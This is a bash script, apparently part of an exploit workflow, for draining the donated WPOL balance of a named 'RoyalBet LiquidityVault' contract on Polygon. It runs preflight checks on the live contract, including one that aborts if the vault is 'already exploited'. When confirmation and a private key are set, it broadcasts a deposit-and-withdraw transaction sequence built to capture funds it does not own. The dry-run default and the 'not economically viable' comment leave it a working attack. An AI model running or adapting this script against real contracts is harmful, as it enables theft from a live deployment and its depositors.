#!/usr/bin/env bash
# EX-412 RoyalBet LiquidityVault — guarded raw EOA sequence submitter.
# Default: prints preflight + plan only. Requires CONFIRM_BROADCAST=YES to send.
set -euo pipefail
cd "$(dirname "$0")"

: "${POLYGON_RPC:?Set POLYGON_RPC (env name only)}"
VAULT=0x4A4E4a65C9FF4cC7c6aAB6B0754731648615F6B5
WPOL=0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270
DEPOSIT=1000000000000000
SHARES=999999999999000
PAYOUT=1012536248871988762

preflight() {
  local shares paused asset bal
  shares=$(cast call "$VAULT" "totalShares()(uint256)" --rpc-url "$POLYGON_RPC" | awk '{print $1}')
  paused=$(cast call "$VAULT" "paused()(bool)" --rpc-url "$POLYGON_RPC")
  asset=$(cast call "$VAULT" "asset()(address)" --rpc-url "$POLYGON_RPC")
  bal=$(cast call "$WPOL" "balanceOf(address)(uint256)" "$VAULT" --rpc-url "$POLYGON_RPC" | awk '{print $1}')
  echo "preflight: asset=$asset totalShares=$shares paused=$paused vaultWPOL=$bal"
  [[ "$asset" == "$WPOL" ]] || { echo "ABORT: asset mismatch"; exit 1; }
  [[ "$shares" == "0" ]] || { echo "ABORT: totalShares != 0 (already exploited)"; exit 1; }
  [[ "$paused" == "false" ]] || { echo "ABORT: vault paused"; exit 1; }
  [[ "$bal" == "1011536248873001299" ]] || { echo "ABORT: donation balance changed"; exit 1; }
  echo "Preflight OK. Gross expected = 1011536248719888762 wei WPOL (~$0.0546) — BELOW $5 NO-GO threshold."
}

preflight

if [[ "${CONFIRM_BROADCAST:-NO}" != "YES" ]]; then
  echo "[DRY-RUN] Not sending. To broadcast (not economically viable; NO-GO) export CONFIRM_BROADCAST=YES and PRIVATE_KEY, then rerun."
  exit 0
fi
: "${PRIVATE_KEY:?Set PRIVATE_KEY env var for broadcast}"
: "${POLYGON_PRIVATE_RPC:-$POLYGON_RPC}"
echo "[BROADCAST] Sending 5 EOA txs via $POLYGON_PRIVATE_RPC"
cast send "$WPOL" "deposit()" --value "$DEPOSIT" --private-key "$PRIVATE_KEY" --rpc-url "$POLYGON_PRIVATE_RPC" --chain 137
cast send "$WPOL" "approve(address,uint256)" "$VAULT" "$DEPOSIT" --private-key "$PRIVATE_KEY" --rpc-url "$POLYGON_PRIVATE_RPC" --chain 137
cast send "$VAULT" "deposit(uint256)" "$DEPOSIT" --private-key "$PRIVATE_KEY" --rpc-url "$POLYGON_PRIVATE_RPC" --chain 137
cast send "$VAULT" "withdraw(uint256)" "$SHARES" --private-key "$PRIVATE_KEY" --rpc-url "$POLYGON_PRIVATE_RPC" --chain 137
cast send "$WPOL" "withdraw(uint256)" "$PAYOUT" --private-key "$PRIVATE_KEY" --rpc-url "$POLYGON_PRIVATE_RPC" --chain 137
